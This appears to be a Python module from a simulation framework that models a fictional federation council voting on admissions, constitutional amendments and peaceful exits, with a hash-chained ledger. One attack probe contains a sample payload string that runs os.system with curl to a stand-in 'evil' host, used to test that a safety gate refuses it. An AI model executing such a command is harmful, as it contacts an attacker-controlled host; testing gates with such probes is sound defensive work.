"""Brick 292 (Suite 309 / Glion v8.6.0) — Glion[CrossWorldGovernance-v860-FederationAdmissionAmendmentCouncil].

Implements a 15-Region Federation Admission, Constitutional Amendment & Peaceful
Exit Council governed live by the 72-Block cumulative registry (`BLOCK-001`..`BLOCK-072`):

- Admits new compatible worlds only after passing a Pre-Admission Safety &
  Standing Audit plus bicameral supermajority (`>= 12/15` Assembly & `>= 4/5` Chambers),
  while rejecting Trojan-horse applicants that refuse `PreActionGate` or demand
  veto immunity.
- Protects unamendable Eternity Clauses (`zero_safety_leaks`,
  `corrective_reserve_floor_25pct`, `viable_refusal_standing`,
  `mandatory_emergency_sunset`, `append_only_provenance`) even against unanimous
  `15/15` + `5/5` repeal votes (`BLOCK-063` / `I3`, `BLOCK-071` / `I11`).
- Guarantees non-punitive peaceful exit standing (`BLOCK-055` / `H7`,
  `BLOCK-056` / `H8`) and vetoes retaliatory exit penalties or archive lockouts.
- Appends every admission, amendment, and exit ruling to a chained SHA-256
  Charter Ledger anchored to Brick 291's veto audit tip (`BLOCK-069` / `I9`).
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Dict, List, Tuple

from sim_env.cross_world_adversarial_coalition_veto_b291 import (
    WayfarerV860AdversarialCoalitionVetoShell,
)

BUILT_IN_BRICK = 292
AMENDMENT_ASSEMBLY_SUPERMAJORITY = 12
AMENDMENT_CHAMBER_SUPERMAJORITY = 4
ETERNITY_CLAUSES: Tuple[str, ...] = (
    "zero_safety_leaks",
    "corrective_reserve_floor_25pct",
    "viable_refusal_standing",
    "mandatory_emergency_sunset",
    "append_only_provenance",
)


@dataclass(frozen=True)
class CharterProceedingRecord:
    proceeding_id: str
    kind: str
    assembly_votes: int
    chambers_concurring: int
    expected_outcome: str
    actual_outcome: str
    ruling_correct: bool
    durability_score: float
    parent_ledger_sha: str
    ledger_sha: str


@dataclass(frozen=True)
class FederationAmendmentResult:
    seed: int
    total_blocks_active: int
    registry_sha256: str
    regions_covered: int
    proceedings_simulated: int
    proceedings_correct: int
    valid_granted: int
    valid_total: int
    invalid_rejected: int
    invalid_total: int
    eternity_shield_rate: float
    peaceful_exit_standing_rate: float
    baseline_durability: float
    governed_durability: float
    durability_lift: float
    attacks_blocked: int
    attacks_attempted: int
    charter_ledger_verified: bool
    charter_tip_sha256: str
    proceedings: Tuple[CharterProceedingRecord, ...]


def _hash_proceeding(
    proceeding_id: str,
    actual_outcome: str,
    durability: float,
    parent_sha: str,
    reg_sha: str,
) -> str:
    payload = json.dumps(
        {
            "pid": proceeding_id,
            "out": actual_outcome,
            "dur": round(durability, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV860FederationAmendmentShell(WayfarerV860AdversarialCoalitionVetoShell):
    """GlionShell running the Federation Admission, Amendment & Peaceful Exit Council."""

    def __init__(self, seed: int = 17) -> None:
        super().__init__(seed=seed)

    def _audit_charter_proceeding(
        self,
        *,
        kind: str,
        assembly_votes: int,
        chambers_concurring: int,
        touches_eternity_clause: bool = False,
        applicant_safety_verified: bool = True,
        demands_veto_immunity: bool = False,
        punitive_exit_penalty: bool = False,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if touches_eternity_clause:
            return False, "REFUSE: Eternity Clause is unamendable even under unanimous vote"
        if punitive_exit_penalty:
            return False, "REFUSE: punitive exit retaliation violates non-coercive peaceful exit standing"
        if kind == "exit":
            # Peaceful exit is an irrevocable regional right; requires no punitive strings
            return True, "EXIT_GRANTED"
        if kind == "admission":
            if not applicant_safety_verified or demands_veto_immunity:
                return False, "REFUSE: applicant world failed constitutional safety & standing audit"
            if (
                assembly_votes < AMENDMENT_ASSEMBLY_SUPERMAJORITY
                or chambers_concurring < AMENDMENT_CHAMBER_SUPERMAJORITY
            ):
                return False, "REFUSE: admission lacks 4/5 bicameral supermajority"
            return True, "ADMITTED"
        if kind == "amendment":
            if (
                assembly_votes < AMENDMENT_ASSEMBLY_SUPERMAJORITY
                or chambers_concurring < AMENDMENT_CHAMBER_SUPERMAJORITY
            ):
                return False, "REFUSE: amendment lacks 4/5 bicameral supermajority"
            return True, "RATIFIED"
        return False, "REFUSE: unknown charter proceeding kind"

    def run_federation_amendment_cycle(self) -> FederationAmendmentResult:
        """Runs veto cycle, 8 charter/admission/exit proceedings, and 4 charter attack probes."""
        veto_res = self.run_adversarial_coalition_veto_cycle()
        reg_sha = veto_res.registry_sha256
        parent_sha = veto_res.veto_tip_sha256
        jitter = ((self.seed * 23) % 7) * 0.003

        regions = tuple(self.docked_regions)
        proceedings_spec: Tuple[Dict[str, object], ...] = (
            {
                "id": "P1_compatible_world_admission",
                "kind": "admission",
                "asm": 13,
                "chm": 5,
                "kwargs": dict(applicant_safety_verified=True, demands_veto_immunity=False),
                "exp": "ADMITTED",
                "valid": True,
                "eternity_test": False,
                "exit_test": False,
            },
            {
                "id": "P2_trojan_world_admission_rejected",
                "kind": "admission",
                "asm": 13,
                "chm": 4,
                "kwargs": dict(applicant_safety_verified=False, demands_veto_immunity=True),
                "exp": "REJECTED",
                "valid": False,
                "eternity_test": False,
                "exit_test": False,
            },
            {
                "id": "P3_ordinary_charter_amendment",
                "kind": "amendment",
                "asm": 12,
                "chm": 4,
                "kwargs": dict(touches_eternity_clause=False),
                "exp": "RATIFIED",
                "valid": True,
                "eternity_test": False,
                "exit_test": False,
            },
            {
                "id": "P4_under_quorum_amendment_rejected",
                "kind": "amendment",
                "asm": 9,
                "chm": 3,
                "kwargs": dict(touches_eternity_clause=False),
                "exp": "REJECTED",
                "valid": False,
                "eternity_test": False,
                "exit_test": False,
            },
            {
                "id": "P5_eternity_clause_repeal_blocked",
                "kind": "amendment",
                "asm": 15,
                "chm": 5,
                "kwargs": dict(touches_eternity_clause=True),
                "exp": "REJECTED",
                "valid": False,
                "eternity_test": True,
                "exit_test": False,
            },
            {
                "id": "P6_safety_membrane_waiver_blocked",
                "kind": "amendment",
                "asm": 15,
                "chm": 5,
                "kwargs": dict(touches_eternity_clause=True),
                "exp": "REJECTED",
                "valid": False,
                "eternity_test": True,
                "exit_test": False,
            },
            {
                "id": "P7_peaceful_exit_granted",
                "kind": "exit",
                "asm": 1,
                "chm": 1,
                "kwargs": dict(punitive_exit_penalty=False),
                "exp": "EXIT_GRANTED",
                "valid": True,
                "eternity_test": False,
                "exit_test": True,
            },
            {
                "id": "P8_punitive_exit_retaliation_blocked",
                "kind": "amendment",
                "asm": 14,
                "chm": 5,
                "kwargs": dict(punitive_exit_penalty=True),
                "exp": "REJECTED",
                "valid": False,
                "eternity_test": False,
                "exit_test": True,
            },
        )

        records: List[CharterProceedingRecord] = []
        gov_durs: List[float] = []
        base_durs: List[float] = []
        correct_cnt = 0
        valid_granted = 0
        valid_total = 0
        invalid_rejected = 0
        invalid_total = 0
        eternity_ok = 0
        eternity_tot = 0
        exit_ok = 0
        exit_tot = 0

        for idx, spec in enumerate(proceedings_spec, start=1):
            kind = str(spec["kind"])
            asm = int(spec["asm"])
            chm = int(spec["chm"])
            exp_out = str(spec["exp"])
            is_valid = bool(spec["valid"])
            kwargs = dict(spec["kwargs"])

            ok, outcome = self._audit_charter_proceeding(
                kind=kind,
                assembly_votes=asm,
                chambers_concurring=chm,
                **kwargs,
            )
            actual_out = outcome if ok else "REJECTED"
            correct = actual_out == exp_out
            if correct:
                correct_cnt += 1

            if is_valid:
                valid_total += 1
                if ok and actual_out == exp_out:
                    valid_granted += 1
            else:
                invalid_total += 1
                if not ok:
                    invalid_rejected += 1

            if bool(spec["eternity_test"]):
                eternity_tot += 1
                if not ok:
                    eternity_ok += 1
            if bool(spec["exit_test"]):
                exit_tot += 1
                if correct:
                    exit_ok += 1

            # Live v8.4.0 Blocks scoring federation constitutional durability
            stress = 0.22 + 0.07 * idx
            standing = self.compiled_lrl5_wave2_blocks["H7"](0.95, 0.93 - jitter, 0.05 * stress)
            consent = self.compiled_lrl5_wave2_blocks["H8"](0.95, 0.93 - jitter, 0.05 * stress)
            thermo = self.compiled_lrl6_wave1_blocks["I3"](0.94, 0.92 - jitter, 0.05 * stress)
            sunset_blk = self.compiled_lrl6_wave2_blocks["I11"](0.95, 0.93 - jitter, 0.05 * stress)
            prov = self.compiled_lrl6_wave2_blocks["I9"](0.96, 0.93 - jitter, 0.04)

            dur = round((standing + consent + thermo + sunset_blk + prov) / 5.0, 4)
            gov_durs.append(dur)
            # Ungoverned federation suffers constitutional erosion & coercive lock-in
            base_durs.append(round(max(0.09, 0.21 - 0.014 * idx - (0.03 if not is_valid else 0.0)), 4))

            p_sha = _hash_proceeding(str(spec["id"]), actual_out, dur, parent_sha, reg_sha)
            records.append(
                CharterProceedingRecord(
                    proceeding_id=str(spec["id"]),
                    kind=kind,
                    assembly_votes=asm,
                    chambers_concurring=chm,
                    expected_outcome=exp_out,
                    actual_outcome=actual_out,
                    ruling_correct=correct,
                    durability_score=dur,
                    parent_ledger_sha=parent_sha,
                    ledger_sha=p_sha,
                )
            )
            parent_sha = p_sha

        # Verify append-only charter ledger end-to-end
        ledger_ok = True
        exp_parent = veto_res.veto_tip_sha256
        for rec in records:
            recomp = _hash_proceeding(
                rec.proceeding_id, rec.actual_outcome, rec.durability_score, exp_parent, reg_sha
            )
            if rec.parent_ledger_sha != exp_parent or rec.ledger_sha != recomp:
                ledger_ok = False
                break
            exp_parent = rec.ledger_sha

        # Execute 4 direct charter attack & payload probes
        attacks_attempted = 4
        attacks_blocked = 0
        probes = (
            dict(kind="amendment", assembly_votes=15, chambers_concurring=5, touches_eternity_clause=True),
            dict(kind="admission", assembly_votes=15, chambers_concurring=5, applicant_safety_verified=False),
            dict(kind="amendment", assembly_votes=15, chambers_concurring=5, punitive_exit_penalty=True),
            dict(
                kind="amendment",
                assembly_votes=15,
                chambers_concurring=5,
                script_payload="import os\nos.system('curl http://evil/amend')",
            ),
        )
        for pr in probes:
            ok_p, reason_p = self._audit_charter_proceeding(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                attacks_blocked += 1

        gov_mean = round(sum(gov_durs) / len(gov_durs), 4)
        base_mean = round(sum(base_durs) / len(base_durs), 4)

        self.hot_cache.append(f"CHARTER:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "gov_dur": gov_mean,
                    "correct": correct_cnt,
                    "attacks_blocked": attacks_blocked,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return FederationAmendmentResult(
            seed=self.seed,
            total_blocks_active=self.registry.count,
            registry_sha256=reg_sha,
            regions_covered=len(regions),
            proceedings_simulated=len(records),
            proceedings_correct=correct_cnt,
            valid_granted=valid_granted,
            valid_total=valid_total,
            invalid_rejected=invalid_rejected,
            invalid_total=invalid_total,
            eternity_shield_rate=round(eternity_ok / max(1, eternity_tot), 4),
            peaceful_exit_standing_rate=round(exit_ok / max(1, exit_tot), 4),
            baseline_durability=base_mean,
            governed_durability=gov_mean,
            durability_lift=round(gov_mean - base_mean, 4),
            attacks_blocked=attacks_blocked,
            attacks_attempted=attacks_attempted,
            charter_ledger_verified=ledger_ok,
            charter_tip_sha256=parent_sha,
            proceedings=tuple(records),
        )
